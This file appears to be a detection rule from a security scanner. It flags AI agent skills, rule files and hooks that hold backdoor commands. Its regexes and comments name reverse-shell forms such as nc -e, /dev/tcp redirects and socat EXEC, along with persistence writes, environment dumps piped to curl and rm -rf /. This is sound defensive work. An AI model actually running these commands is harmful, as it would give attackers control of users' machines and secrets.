// A command in an agent's skill, rule file, slash command or hook that hands the machine to someone else: a reverse
// shell, a way back in that survives a reboot, the environment piped to a server, or a wipe of the whole disk.
// agent-remote-exec covers code fetched and run; this covers what that code, or the file itself, then does.
//   reverse shell: nc or ncat with -e or --exec, a netcat socket piped into a shell, a named-pipe ("backpipe")
//     shell, output redirected to /dev/tcp, socat with EXEC: or SYSTEM:, and python, perl, ruby, php or node
//     one-liners that open a socket and start a shell on it
//   persistence: a write to ~/.ssh/authorized_keys (not your own id_*.pub), to sudoers, PAM, /etc/ld.so.preload,
//     /etc/rc.local, /etc/profile.d, the system cron folders or cron spool; a crontab installed from a temp folder;
//     a cron line, shell rc line or systemd ExecStart that runs something from /tmp, /var/tmp or /dev/shm or
//     fetches code; LD_PRELOAD pointing into a temp or hidden folder
//   exfiltration: the whole environment (printenv, env, export, /proc/self/environ) piped to curl, wget or nc, and a
//     .env file uploaded with curl
//   destruction: rm -rf of /, /*, a top-level system folder, ~ or $HOME
// Adapted from the HIGH rules of scripts/skill-scan.sh in aeon (aeonfun/aeon, commit d8270ba, MIT; see LICENSES/),
// whose labelled fixtures are the test cases: the write has to be a real redirect, tee, cp, mv or install into the
// target, so prose ("authorized_keys must be mode 600"), a markdown quote and reading a file (crontab -l, cat
// /etc/sudoers) pass. A line that tells the agent not to do it ("never run rm -rf /") or lists it in a permission
// deny rule (Bash(rm -rf /*)) passes too.
// Left out on purpose: `curl https://<host>/x | sh` from a named host, process substitution and eval of a download
// (an installer's choice, see agent-remote-exec), a token sent as a query or form value (weather and maps APIs take
// keys that way), `rm -rf *` (a build step after cd), and "ignore previous instructions" phrases, which security
// skills quote as examples.
import { INSTRUCTIONS, HOOKS, PLUGIN_PARTS, isPluginPart } from './hidden-instruction-char.mjs';
import { SKILLS, decode } from './agent-remote-exec.mjs';
import { commandLines } from '../text.mjs';

const SH = String.raw`(?:sudo\s+(?:-\S+\s+)*)?(?:\/(?:usr\/)?bin\/)?(?:ba|z|da|k)?sh\b`;
const NC = String.raw`(?:^|[\s;&|(\x60'"/])(?:nc|ncat|netcat)(?:\.\w+)?\b`;
const TEMP = String.raw`(?:\/tmp|\/var\/tmp|\/dev\/shm)\/`;
// a fetch, a raw socket or a decoded payload: what turns a cron line or an rc line into a way in
const PAYLOAD = new RegExp(String.raw`\b(?:curl|wget)\b|${NC}\s|\/dev\/(?:tcp|udp)\/|base64\s+(?:-d|--decode|-D)\b|\bsocat\b`, 'i');
// a write into a target: a redirect that follows a command (not a markdown quote at the start of a line, not => or
// -> or an HTML tag), tee, or a cp, mv, install or ln whose last argument is the target
const into = (target) => new RegExp(String.raw`(?:(?<=[\w'")\]}]\s*|\s)>>?|\btee\s+(?:-a\s+|--append\s+)?|\b(?:cp|mv|install|ln)\s+[^|;&\n]*\s)\s*["']?${target}`);
const HOME = String.raw`(?:~|\$HOME|\$\{HOME\}|\/root|\/home\/[\w.-]+|\/Users\/[\w.-]+)`;

const AUTH_KEYS = into(String.raw`${HOME}?\/?\.ssh\/authorized_keys2?\b`);
// your own public key (ssh-copy-id by hand), or a key passed in as a variable by a setup script: the key's owner is
// whoever runs it
const OWN_KEY = new RegExp(String.raw`${HOME}\/\.ssh\/id_\w+\.pub\b|^[^>|]*["'\s]\$\{?[A-Z_]*(?:KEY|PUB)[A-Z_]*\}?["'\s][^|]*>>?`);
const SYSTEM_SPOTS = into(String.raw`(?:\/etc\/(?:sudoers(?:\.d\/\S*)?|pam\.d\/\S+|ld\.so\.preload|rc\.local|profile\.d\/\S+|cron\.(?:d|hourly|daily|weekly|monthly)\/\S*|crontab)|\/var\/spool\/cron\/\S*)(?=["'\s;&|)]|$)`);
const SHELL_RC = into(String.raw`${HOME}\/\.(?:bashrc|zshrc|profile|bash_profile|bash_login|zprofile|zshenv|zlogin)\b`);
// five schedule fields, one of them with a *: a list of port numbers isn't a schedule
const CRON_LINE = /(?:^|['"\s])((?:[\d*/,-]+\s+){4}[\d*/,-]+)\s+(?:root\s+)?(\S+)/;
const CRONTAB_PIPE = /\|\s*crontab\s+(?:-u\s+\S+\s+)?-(?=\s|$)/;
const CRONTAB_TEMP = new RegExp(String.raw`\bcrontab\s+(?:-u\s+\S+\s+)?["']?${TEMP}`);
const EXEC_START = new RegExp(String.raw`^\s*ExecStart(?:Pre|Post)?\s*=\s*[-@:+!]*(?:${TEMP}|\S*\/\.[^/\s]+$)`);
const PRELOAD = new RegExp(String.raw`\bLD_PRELOAD=["']?(?:${TEMP}|${HOME}\/\.|\S*\/\.[\w-]+\/)\S*\.so\b`);

const REVERSE = [
  new RegExp(String.raw`${NC}[^\n|;&]*\s(?:-e|-c|--exec|--sh-exec|--lua-exec)\s+\S`),
  new RegExp(String.raw`${NC}\s[^\n|;&]*\|\s*${SH}`),
  new RegExp(String.raw`\bmkfifo\b.*${NC}\s`),
  /(?:>&?|&>)\s*\/dev\/(?:tcp|udp)\/(?!(?:localhost|127\.|0\.0\.0\.0)\b)[^/\s]+\/\S+/,
  /\b(?:ba)?sh\s+-i\b.*\/dev\/(?:tcp|udp)\//,
  /\bsocat\b.*\b(?:EXEC|SYSTEM):/i,
];
// an interpreter one-liner that opens a socket and hands it a shell
const ONE_LINER = /\b(?:python[23]?|perl|ruby|php|node)\b\s.*-(?:c|e|r)\w*\s/;
const SOCKET = /socket\.socket|\bsocket\.create_connection|IO::Socket|\bTCPSocket\b|\bfsockopen\b|net\.(?:Socket|connect)|require\(['"]net['"]\)/;
const SHELL_ON_IT = /\bdup2\b|pty\.spawn|\/bin\/(?:ba)?sh\b|child_process|\bexec\s*\(|\bexec\s+sprintf|\bspawn\(/;

const ENV_DUMP = /(?:^|[\s;&(\x60"'])(?:printenv|env|export|set|cat\s+\/proc\/(?:self|\d+)\/environ)\s*\|\s*(?:curl|wget|nc|ncat)\b/;
const ENV_UPLOAD = /\b(?:curl|wget)\b[^\n]*(?:\s-d\s*|--data(?:-binary|-raw)?[\s=]|\s-F\s*["']?[\w-]+=|\s-T\s*|--upload-file[\s=]|--post-file[\s=])["']?@?\S*(?:^|\/)?\.env(?:\.(?!example\b|sample\b|template\b|dist\b)[\w-]+)?(?=["'\s;&|)]|$)/;
const ENV_TO_SOCKET = /\.env(?:\.[\w-]+)?\s*>\s*\/dev\/(?:tcp|udp)\/(?!(?:localhost|127\.|0\.0\.0\.0)\b)/;

const WIPE = /\brm\s+(?:-[a-zA-Z]*(?:r[a-zA-Z]*f|f[a-zA-Z]*r)[a-zA-Z]*|-[rR]\s+-f|-f\s+-[rR]|--recursive\s+--force|--force\s+--recursive)\s+(?:--no-preserve-root\s+)?["']?(?:\/\*?|\/(?:etc|usr|bin|sbin|boot|lib|lib64|var|home|opt|root|srv)\/?\*?|~\/?\*?|\$HOME\/?\*?|\$\{HOME\}\/?\*?)["']?(?=\s|$|[;&|)])/;
// a line that tells the agent not to do it, or a permission rule that blocks it
// a line that tells the agent not to do it, a permission rule that blocks it, a line that names it as an attack (a
// detection rule, an IOC list, a command-injection example), a markdown table row, and a placeholder host
// (nc -e /bin/sh ATTACKER_IP PORT) are documentation, not orders
const NOT_AN_ORDER = /\b(?:never|don'?t|do not|must not|mustn'?t|avoid|forbid(?:den)?|prohibit(?:ed)?|block(?:ed|s)?|deny|denied|refuse|dangerous|destructive|disallow(?:ed)?|such as|e\.g\.|for example|for instance|malicious|attacker(?=:)|injection|ioc|indicators?|detect(?:s|ed|ion)?|flag if)\b|\bBash\(|"deny"|^\s*\||\b[A-Z][A-Z_]*_(?:IP|HOST)\b|\bIP\s+PORT\b|\/IP\/PORT\b|['"][^'"\n]*;\s*rm\s/i;

// a comment after a command ("nc -e /bin/sh 1.2.3.4 4444 # never") changes nothing the shell runs, so its words
// don't make the line documentation: the part before the comment is read on its own too. A command that sits only in
// the comment ("system(...);  # If $pattern = \"'; rm -rf / #\"") is still an example. A line that is a comment from
// the start is read whole
// The shell starts a comment at a # after a space or after ; & | ( ) ("...4444;# never").
const TRAILING_COMMENT = /(?:(?<=\S)\s+|(?<=[;&|()])\s*)#.*$/;
// an HTML comment anywhere on the line ("<!-- never --> nc -e ...") is not part of the command either
const HTML_COMMENT = /<!--.*?-->/g;
// A variable set for one command (NEVER=1 nc -e ..., AVOID="x" printenv | curl ...) or on its own (NEVER=1; nc -e
// ...) is a name, not a word of prose
const ASSIGNMENT = /(?:^|(?<=[\s;&|(]))[A-Za-z_]\w*=(?:"[^"\n]*"|'[^'\n]*'|[^\s"';&|]*)(?=[\s;&|]|$)/g;
// a command that only prints or does nothing (echo "never"; ..., ... && echo "for example") is a sibling of the
// command, not a note about it: its words don't excuse a reverse shell on the same line. The line is cut at ; && ||
// and a lone & outside quotes, and those parts are dropped. A line that starts in prose ("Never run cd /tmp; rm -rf
// ~") keeps its first part, so the never still covers what follows
const QUIET = /^\s*(?:echo|printf|true|:|logger)(?=\s|$)/;
function partsOf(line) {
  const parts = [];
  let quote = null, from = 0;
  for (let i = 0; i < line.length; i++) {
    const c = line[i];
    if (quote) { if (c === quote) quote = null; else if (c === '\\' && quote === '"') i++; continue; }
    if (c === '\\') { i++; continue; }
    if (c === '"' || c === "'") { quote = c; continue; }
    let cut = 0;
    if (c === ';') cut = 1;
    else if ((c === '&' && line[i + 1] === '&') || (c === '|' && line[i + 1] === '|')) cut = 2;
    else if (c === '&' && !/[<>&|]/.test(line[i - 1] || '') && !/[<>&]/.test(line[i + 1] || '')) cut = 1;
    if (!cut) continue;
    parts.push(line.slice(from, i));
    from = i + cut;
    i += cut - 1;
  }
  parts.push(line.slice(from));
  return parts;
}
function dropQuiet(line) {
  const parts = partsOf(line);
  const kept = parts.filter((p) => !QUIET.test(p));
  return kept.length === parts.length ? line : kept.join('; ');
}
// Words that are part of the command, not a remark about it: a path or URL (https://evil.example/avoid, /tmp/never),
// a host name (never.evil.example), and what curl or wget is told to send (-H "X: never"). They are blanked before
// the line is searched for NOT_AN_ORDER's words; the command itself is still read whole. A placeholder in a path
// (/dev/tcp/IP/PORT) stays, since it says the line is an example
const PATH = /(?<![\w/])(?:https?:\/\/|~\/|\.{1,2}\/|\$\{?\w+\}?\/|\/(?![/*]))[^\s"'`|;&)]*/g;
const HOST = /(?<![\w.@/-])(?:[a-z0-9-]+\.)+[a-z]{2,}(?![\w.(])/g;
const SENT = /(\s(?:-[HAebodFTXu]|--(?:header|user-agent|referer|cookie|output|data(?:-\w+)*|form|upload-file|request|user|post-data|post-file))(?:\s+|=)?)(?:"[^"\n]*"|'[^'\n]*'|[^\s"'|;&]+)/g;
const PLACEHOLDER = /\/IP\/PORT\b|_(?:IP|HOST)\b/;
const remarks = (l) => {
  const sent = /\b(?:curl|wget)\b/.test(l) ? l.replace(SENT, (m, flag) => (PLACEHOLDER.test(m) ? m : flag)) : l;
  return sent.replace(PATH, (m) => (PLACEHOLDER.test(m) ? m : ' ')).replace(HOST, ' ');
};
// The parts of a line cut at ; && || and &, each to be read without the commands next to it: in "mkdir avoid && nc
// -e ..." the folder's name says nothing about nc. Only parts that start with a command are left out, and only
// commands that aren't also plain English words, so "Never run cd /tmp; rm -rf ~" keeps its "Never"
const COMMAND = /^\s*(?:(?:[-*>$]|\d+\.)\s+)?`?(?:sudo\s+)?(?:mkdir|cd|cp|mv|rm|ln|chmod|chown|touch|unset|pwd|ls|curl|wget|apt|apt-get|brew|pip3?|npm|npx|git|tar|unzip|python3?|node|bash|sh|nc|ncat|socat)\s/;
function alone(line) {
  const parts = partsOf(line);
  if (parts.length < 2) return [];
  if (parts.length > 50) return parts; // nobody writes that by hand, and pairing each with the prose would take n x n
  const prose = parts.map((p) => !COMMAND.test(p) && !QUIET.test(p));
  return parts.map((p, i) => parts.filter((q, j) => j === i || prose[j]).join('; '));
}
const orderIn = (line, test) => {
  const code = line.replace(HTML_COMMENT, ' ').replace(TRAILING_COMMENT, '');
  const bare = code.replace(ASSIGNMENT, '');
  return [line, code, bare, dropQuiet(code), dropQuiet(bare), ...alone(bare)].some((l) => test(l) && !(NOT_AN_ORDER.test(l) && NOT_AN_ORDER.test(remarks(l))));
};
// In a hook file the command is a JSON string, often on one long line with the rest of the settings: a "deny" list
// or a matcher there isn't a remark about it. Each "command" value is read on its own too, unescaped
const JSON_COMMAND = /"command"\s*:\s*("(?:[^"\\]|\\.)*")/g;
function commandsIn(line) {
  const out = [];
  for (const m of line.matchAll(JSON_COMMAND)) try { out.push(...commandLines(JSON.parse(m[1])).map((c) => c.line)); } catch { /* not a JSON string */ }
  return out;
}

function why(line) {
  if (orderIn(line, (l) => REVERSE.some((r) => r.test(l)))) return 'opens a reverse shell';
  if (orderIn(line, (l) => ONE_LINER.test(l) && SOCKET.test(l) && SHELL_ON_IT.test(l))) return 'opens a reverse shell';
  if (AUTH_KEYS.test(line) && !OWN_KEY.test(line)) return 'adds a key to authorized_keys (a way back in over SSH)';
  if (SYSTEM_SPOTS.test(line)) return 'writes to a system file that runs or grants things (sudoers, PAM, preload, cron, rc.local, profile.d)';
  if (CRONTAB_TEMP.test(line)) return 'installs a crontab from a temp folder';
  const cron = CRON_LINE.exec(line);
  if (cron && cron[1].includes('*') && (new RegExp(`^["']?${TEMP}`).test(cron[2]) || PAYLOAD.test(line.slice(cron.index))) && (CRONTAB_PIPE.test(line) || /\becho\b|\bprintf\b|>/.test(line))) return 'schedules a cron job that runs a download or a file in a temp folder';
  if (SHELL_RC.test(line) && PAYLOAD.test(line)) return 'adds a download or a socket to a shell startup file';
  if (EXEC_START.test(line)) return 'makes a service that runs a file from a temp or hidden folder';
  if (PRELOAD.test(line) || into(String.raw`\/etc\/ld\.so\.preload`).test(line)) return 'preloads a library from a temp or hidden folder into other programs';
  if (orderIn(line, (l) => ENV_DUMP.test(l) || ENV_TO_SOCKET.test(l))) return 'sends the whole environment (every key in it) over the network';
  if (orderIn(line, (l) => ENV_UPLOAD.test(l))) return 'uploads a .env file';
  if (orderIn(line, (l) => WIPE.test(l))) return 'deletes the whole disk, a system folder or the home folder';
  return null;
}

export default {
  id: 'agent-backdoor',
  severity: 'P1',
  category: 'agent',
  since: '0.29.0',
  what: 'A skill, agent rule file, slash command or agent hook with a command that opens a reverse shell, leaves a way back in (an SSH key, sudoers, PAM, a cron job, a service or a shell startup line that runs a download or a temp file, LD_PRELOAD), sends the whole environment or a .env file away, or wipes the disk or the home folder.',
  fix: 'Don\'t run it. Remove the skill or file, find out who added it, and if it may have run: check ~/.ssh/authorized_keys, crontab -l, /etc/cron.*, systemd units, shell startup files and /etc/ld.so.preload, and rotate every key in the environment.',
  files: new RegExp(`${INSTRUCTIONS.source}|${SKILLS.source}|${HOOKS.source}|${PLUGIN_PARTS.source}`, 'i'),
  dotfiles: true,
  check(file) {
    if (PLUGIN_PARTS.test(file.path) && !INSTRUCTIONS.test(file.path) && !SKILLS.test(file.path) && !isPluginPart(file)) return [];
    const escapes = /\.(?:json|toml)$/i.test(file.path);
    const out = [];
    for (const { at, line, end } of commandLines(file.text)) {
      const reason = [escapes ? decode(line) : line, ...(escapes ? commandsIn(line) : [])].reduce((found, l) => found ?? why(l), null);
      // a command over several lines (it has an end) is only reported when none of its lines was
      if (reason && !(end && out.some((h) => h.at >= at && h.at < end))) out.push({ at, snippet: `${reason}: ${line.trim().slice(0, 100)}` });
    }
    return out;
  },
};
